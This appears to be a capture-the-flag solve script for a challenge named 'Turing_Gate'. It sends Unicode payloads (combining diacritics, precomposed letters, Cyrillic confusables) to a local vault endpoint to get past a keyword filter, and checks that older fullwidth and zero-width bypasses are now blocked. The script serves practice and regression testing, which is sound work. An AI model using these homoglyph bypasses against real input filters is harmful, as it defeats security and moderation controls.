"""Live-verified solve script for Turing_Gate.

Walks the same path a solver does: confirm the target word is blocked,
confirm the obvious re-encodings are dead ends, notice the staging-mirror
trap for what it is, then get through with a homoglyph.

Payloads are built from explicit Unicode codepoints rather than typed as
literal characters, so the technique is legible in this file instead of
being invisible source code.

Usage: python solve.py [http://host:port]
"""
import sys

import requests

# Windows consoles default to a legacy codepage (cp1252) that can't encode
# the Unicode payloads below -- printing them with the default stdout
# encoding crashes with UnicodeEncodeError even though the actual
# HTTP request/response (the part that matters) already succeeded. Force
# UTF-8 output so the demo doesn't crash on the exact machine this repo is
# built and shown on.
if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8013"

ZWSP = chr(0x200B)

# The two payloads the 2026-08 mock event's write-up published. Both are
# handled by the filter now; they are kept here as explicit negative
# checks so a regression that reopened either would be obvious.
FULLWIDTH_UNLOCK = "".join(chr(c) for c in (0xFF55, 0xFF4E, 0xFF4C, 0xFF4F, 0xFF43, 0xFF4B))
ZERO_WIDTH_UNLOCK = ZWSP.join(list("unlock"))

# What works now. The vault's parser strips combining marks and folds
# confusable letters to their Latin twins; the checkpoint's does neither.
COMBINING_UNLOCK = "u" + chr(0x0301) + "nlock"            # u + COMBINING ACUTE
PRECOMPOSED_UNLOCK = "unl" + chr(0x00F6) + "ck"           # o with diaeresis
CYRILLIC_UNLOCK = "unl" + chr(0x043E) + chr(0x0441) + chr(0x043A)  # Cyrillic o, es, ka

ATTEMPTS = [
    ("naive direct word (expect BLOCKED)", "unlock"),
    ("leetspeak (expect BLOCKED, filter handles it)", "un10ck"),
    ("published fullwidth payload (expect BLOCKED now)", FULLWIDTH_UNLOCK),
    ("published zero-width payload (expect BLOCKED now)", ZERO_WIDTH_UNLOCK),
    ("'override' -- the staging mirror trap, NOT a win", "override"),
    ("combining diacritic on the first letter", COMBINING_UNLOCK),
    ("precomposed diacritic in the middle", PRECOMPOSED_UNLOCK),
    ("Cyrillic confusables for o/c/k", CYRILLIC_UNLOCK),
]


def attempt(command):
    r = requests.post(f"{BASE}/vault", json={"command": command}, timeout=10)
    return r.status_code, r.json()


for label, payload in ATTEMPTS:
    status_code, data = attempt(payload)
    print(f">>> {label}")
    print(f"    payload repr: {payload!r}")
    print(f"    HTTP {status_code}: {data}\n")

    # A "flag" field alone proves nothing -- the staging mirror returns
    # one too, from an envelope that is otherwise identical to the win.
    # Only the primary vault counts.
    if data.get("flag") and data.get("vault") == "primary":
        print(f"FLAG FOUND: {data['flag']}")
        sys.exit(0)
    if data.get("flag"):
        print(f"    (ignored: {data.get('vault')} vault, not the primary one)\n")

print("No flag found.")
sys.exit(1)
